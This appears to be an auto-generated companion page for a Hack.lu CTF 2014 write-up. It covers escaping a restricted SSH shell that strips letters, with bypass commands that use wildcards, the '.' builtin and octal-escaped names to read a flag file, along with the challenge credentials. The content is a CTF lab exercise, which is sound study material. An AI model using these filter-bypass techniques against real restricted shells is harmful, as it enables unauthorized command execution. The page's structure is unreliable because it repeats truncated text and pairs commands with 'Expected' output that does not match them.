# Hack.lu CTF 2014: Gunslinger Joe’s private Terminal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-01A2509105EFAB16`
> Repository: ctfs/write-ups-2014
> Original path: hack-lu-ctf-2014/gunslinger-joes-private-terminal/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/hack-lu-ctf-2014/gunslinger-joes-private-terminal/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack Lu CTF 2014
**Difficulty:** 

## Description

Let’s connect to the SSH server using gunslinger_joe as both the username and password, as stated in the challenge description: So we indeed have access to a shell, but something strange is going on… It seems like some characters are being filtered. Entering - reveals that our input is passed as an argument to bash: Realizing that causing a syntax error results in a helpful error message, I entered all printable ASCII characters to see which ones would be removed: So yeah, all alphabetic characters are removed from the input. Entering * reveals that there’s a file named FLAG in the current working directory: Let’s check the root directory: Hmm, what would the first item in /bin/* be? Yay! /*

## Concept

Let’s connect to the SSH server using gunslinger_joe as both the username and password, as stated in the challenge description: So we indeed have access to a shell, but something strange is going on… It seems like some characters are being filtered. Entering - reveals that our input is passed as an argument to bash: Realizing that causing a syntax error results in a helpful error message, I entered all printable ASCII characters to see which ones would be removed: So yeah, all alphabetic characters are removed from the input. Entering * reveals that there’s a file named FLAG in the current working directory: Let’s check the root directory: Hmm, what would the first item in /bin/* be? Yay! /*

## Objective

Reproduce the documented solution for Hack.lu CTF 2014: Gunslinger Joe’s private Terminal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)
- Alternate solution #1

## Tools

strings, file

## Phases

### analysis: Write-up

Let’s connect to the SSH server using gunslinger_joe as both the username and password, as stated in the challenge description: So we indeed have access to a shell, but something strange is going on… It seems like some characters are being filtered. Entering - reveals that our input is passed as an argument to bash: Realizing that causing a syntax error results in a helpful error message, I entered all printable ASCII characters to see which ones would be removed: So yeah, all alphabetic charact

```bash
ssh -p 1403 gunslinger_joe@wildwildweb.fluxfingers.net
gunslinger_joe@wildwildweb.fluxfingers.net's password:

           ,'-',
          :-----:
      (''' , - , ''')
      \   ' .  , `  /
       \  '   ^  ? /
        \ `   -  ,'
         `j_ _,'       Gunslinger Joe's
    ,- -`\ \  /f        Private Terminal
  ,-      \_\/_/'-
 ,                 `,
 ,          Joe      ,
      /\          \
|    /             \   ',
,   f  :           :`,  ,
<...\  ,           : ,- '
\,,,,\ ;           : j  '
 \    \            :/^^^^'
  \    \            ; ''':
    \   -,         -`.../
     '    - -,`,--`
      \_._'-- '---:

id
ls
ls -lsa
: -: command not found
```

**Expected:** :!id
uid=1000(gunslinger_joe) gid=1000(gunslinger_joe) groups=1000(gunslinger_joe)

:!cat FLAG
<REDACTED_FLAG>

### analysis: Write-up (command 2)

Let’s connect to the SSH server using gunslinger_joe as both the username and password, as stated in the challenge description: So we indeed have access to a shell, but something strange is going on… It seems like some characters are being filtered. Entering - reveals that our input is passed as an argument to bash: Realizing that causing a syntax error results in a helpful error message, I entered all printable ASCII characters to see which ones would be removed: So yeah, all alphabetic charact

```bash
-
: -
: invalid option
Usage:  bash [GNU long option] [option] ...
  bash [GNU long option] [option] script-file ...
GNU long options:
  --debug
  --debugger
  --dump-po-strings
  --dump-strings
  --help
  --init-file
  --login
  --noediting
  --noprofile
  --norc
  --posix
  --rcfile
  --restricted
  --verbose
  --version
Shell options:
  -ilrsD or -c command or -O shopt_option   (invocation only)
  -abefhkmnptuvxBCHP or -o option
```

**Expected:** :!id
uid=1000(gunslinger_joe) gid=1000(gunslinger_joe) groups=1000(gunslinger_joe)

:!cat FLAG
<REDACTED_FLAG>

### analysis: Write-up (command 3)

Let’s connect to the SSH server using gunslinger_joe as both the username and password, as stated in the challenge description: So we indeed have access to a shell, but something strange is going on… It seems like some characters are being filtered. Entering - reveals that our input is passed as an argument to bash: Realizing that causing a syntax error results in a helpful error message, I entered all printable ASCII characters to see which ones would be removed: So yeah, all alphabetic charact

Documented artifact:
$ () { :;} `() { :;}  !"#$%&\'()*+,-./0123456789:;?@[\\]^_`{|}~'
: -c: line 0: syntax error near unexpected token `)'
: -c: line 0: `() { :;} `() { :;}  !"#$%&\'()*+,-./0123456789:;?@[\\]^_`{|}~''

**Expected:** :!id
uid=1000(gunslinger_joe) gid=1000(gunslinger_joe) groups=1000(gunslinger_joe)

:!cat FLAG
<REDACTED_FLAG>

### exploitation: Alternate solution #1

A shorter solution than the one depicted above, is the following. Entering the character . displayed the error That looks like . is interpreted as a command. Earlier having figured out that * was a working way to iterate all files in the current directory, the following command yielded the right result: It’s still an error, but at least it delivers.

```bash
.
: line 0: .: filename argument required
.: usage: . filename [arguments]
```

### exploitation: Alternate solution #1 (command 2)

A shorter solution than the one depicted above, is the following. Entering the character . displayed the error That looks like . is interpreted as a command. Earlier having figured out that * was a working way to iterate all files in the current directory, the following command yielded the right result: It’s still an error, but at least it delivers.

```bash
. *
./FLAG: line 1: <REDACTED_FLAG>: command not found
```

### exploitation: Alternate solution #2

Encode the file name FLAG in octal and pass it as an argument to .:

```bash
. $'\106\114\101\107'
./FLAG: line 1: <REDACTED_FLAG>: command not found
```

### exploitation: Alternate solution #3

Encode cat in octal and pass the ???? wildcard pattern as the argument: This works because FLAG is the first (and only) file with a name that is four characters long, within the current working directory.

```bash
$'\143\141\164' ????
<REDACTED_FLAG>
```

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `hack-lu-ctf-2014/gunslinger-joes-private-terminal/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/hack-lu-ctf-2014/gunslinger-joes-private-terminal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
